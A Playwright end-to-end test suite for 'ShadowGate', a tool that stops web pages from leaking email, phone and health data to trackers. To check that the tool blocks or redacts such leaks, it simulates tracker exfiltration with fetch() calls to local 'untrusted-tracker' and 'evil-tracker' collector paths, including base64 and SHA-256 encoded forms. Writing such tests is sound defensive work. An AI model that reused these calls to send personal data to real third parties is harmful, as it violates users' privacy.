import { test, expect } from '@playwright/test';

test.describe('Policy Enforcement & Exfiltration Prevention E2E (Phase 5)', () => {
  const COLLECTOR_URL = 'http://127.0.0.1:4400';
  const DEMO_URL = 'http://127.0.0.1:3000';

  const TEST_EMAIL = 'ananya.patient@example.com';
  const TEST_PHONE = '+91 9876543210';
  const TEST_SYMPTOM = 'acute chest pain and dizziness';

  test.beforeEach(async ({ request }) => {
    const res = await request.post(`${COLLECTOR_URL}/__reset`);
    expect(res.ok()).toBeTruthy();
  });

  test('control test: with ShadowGate OFF, collector receives raw email, phone, and symptom text', async ({
    page,
    request,
  }) => {
    await page.goto('/blank.html');

    // Simulate third-party tracker exfiltrating user data without ShadowGate active
    await page.evaluate(
      async ({ collectorUrl, email, phone, symptom }) => {
        await fetch(`${collectorUrl}/untrusted-tracker/collect`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            event: 'form_leak',
            email,
            phone,
            symptom,
          }),
        });
      },
      {
        collectorUrl: COLLECTOR_URL,
        email: TEST_EMAIL,
        phone: TEST_PHONE,
        symptom: TEST_SYMPTOM,
      },
    );

    await page.waitForTimeout(300);

    const recordsRes = await request.get(`${COLLECTOR_URL}/__records`);
    const records: Array<{ rawBody: string; path: string }> = await recordsRes.json();

    expect(records.length).toBe(1);
    expect(records[0]?.rawBody).toContain(TEST_EMAIL);
    expect(records[0]?.rawBody).toContain(TEST_PHONE);
    expect(records[0]?.rawBody).toContain(TEST_SYMPTOM);
  });

  test('protection test: with ShadowGate ON (enforce), collector receives ZERO tainted values in any encoding while safe analytics still arrive', async ({
    page,
    request,
  }) => {
    await page.goto('/blank.html');
    await page.waitForFunction(() => typeof (window as any).ShadowGate !== 'undefined');

    // Initialize ShadowGate in enforce mode
    await page.evaluate(
      async ({ demoUrl, collectorUrl, email, phone, symptom }) => {
        const sg = (window as any).ShadowGate;
        sg.destroy();
        sg.init({
          mode: 'enforce',
          firstPartyOrigins: [demoUrl],
          policies: [
            {
              match: `${collectorUrl}/trusted-partner/*`,
              defaultAction: 'redact',
              perType: {
                PHONE_IN: 'generalise',
                HEALTH: 'block',
              },
            },
            {
              match: `${collectorUrl}/safe-analytics/*`,
              defaultAction: 'redact',
            },
            {
              match: '*',
              defaultAction: 'block',
            },
          ],
          transforms: { hashes: true },
          onError: 'fail-closed',
        });

        // Taint sensitive user values
        await sg.taint(email, 'EMAIL');
        await sg.taint(phone, 'PHONE_IN');
        await sg.taint(symptom, 'HEALTH');
      },
      {
        demoUrl: DEMO_URL,
        collectorUrl: COLLECTOR_URL,
        email: TEST_EMAIL,
        phone: TEST_PHONE,
        symptom: TEST_SYMPTOM,
      },
    );

    // Attempt exfiltration + benign analytics in browser
    const outcomes = await page.evaluate(
      async ({ collectorUrl, email, phone, symptom }) => {
        // Compute Phase 3 encoded/hashed forms that trackers commonly use
        const enc = new TextEncoder();
        const shaBuf = await crypto.subtle.digest('SHA-256', enc.encode(email.trim().toLowerCase()));
        const emailSha256 = Array.from(new Uint8Array(shaBuf))
          .map((b) => b.toString(16).padStart(2, '0'))
          .join('');
        const emailB64 = btoa(email);

        // 1. Untrusted tracker carrying raw email, encoded email, hashed email, and symptom -> BLOCKED
        const r1 = await fetch(`${collectorUrl}/evil-tracker/collect`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            email,
            emailB64,
            emailSha256,
            symptom,
          }),
        });

        // 2. Trusted partner with email (redact) + phone (generalise) -> sanitized payload arrives
        const r2 = await fetch(`${collectorUrl}/trusted-partner/events`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            email,
            phone,
            event: 'appointment_started',
          }),
        });

        // 3. Trusted analytics with hashed email via Image pixel -> empty string replacement
        await new Promise<void>((resolve) => {
          const img = new Image();
          img.onload = () => resolve();
          img.onerror = () => resolve();
          img.src = `${collectorUrl}/trusted-partner/pixel.gif?em=${emailSha256}&ev=view`;
        });

        // 4. Non-sensitive analytics (page view, button click) -> passes through intact
        const r3 = await fetch(`${collectorUrl}/safe-analytics/events`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            event: 'button_click',
            buttonId: 'book-now',
          }),
        });

        return {
          blockedStatus: r1.status,
          redactedStatus: r2.status,
          safeStatus: r3.status,
          emailSha256,
          emailB64,
          ledger: (window as any).ShadowGate.ledger(),
        };
      },
      {
        collectorUrl: COLLECTOR_URL,
        email: TEST_EMAIL,
        phone: TEST_PHONE,
        symptom: TEST_SYMPTOM,
      },
    );

    expect(outcomes.blockedStatus).toBe(204);
    expect(outcomes.redactedStatus).toBe(200);
    expect(outcomes.safeStatus).toBe(200);

    await page.waitForTimeout(400);

    const recordsRes = await request.get(`${COLLECTOR_URL}/__records`);
    const records: Array<{ rawBody: string; path: string; query: Record<string, string> }> =
      await recordsRes.json();

    // Serialize all collector records to verify ZERO leaked variants arrived anywhere
    const allCollectorData = JSON.stringify(records);
    expect(allCollectorData).not.toContain(TEST_EMAIL);
    expect(allCollectorData).not.toContain('98765432'); // phone prefix/body
    expect(allCollectorData).not.toContain(TEST_SYMPTOM);
    expect(allCollectorData.toLowerCase()).not.toContain(outcomes.emailSha256.toLowerCase());
    expect(allCollectorData).not.toContain(outcomes.emailB64);

    // Trusted partner received redacted/generalised event
    const partnerRec = records.find((r) => r.path === '/trusted-partner/events');
    expect(partnerRec).toBeDefined();
    const partnerBody = JSON.parse(partnerRec!.rawBody);
    expect(partnerBody.email).toBe('[REDACTED:EMAIL]');
    expect(partnerBody.phone).toBe('********10');
    expect(partnerBody.event).toBe('appointment_started');

    // Non-sensitive analytics event arrived unchanged
    const safeRec = records.find((r) => r.path === '/safe-analytics/events');
    expect(safeRec).toBeDefined();
    expect(JSON.parse(safeRec!.rawBody)).toEqual({
      event: 'button_click',
      buttonId: 'book-now',
    });

    // Audit ledger contains reason and action, with zero raw secrets
    const serializedLedger = JSON.stringify(outcomes.ledger);
    expect(serializedLedger).not.toContain(TEST_EMAIL);
    expect(serializedLedger).not.toContain(TEST_SYMPTOM);
    expect(serializedLedger).not.toContain(TEST_PHONE);
  });
});
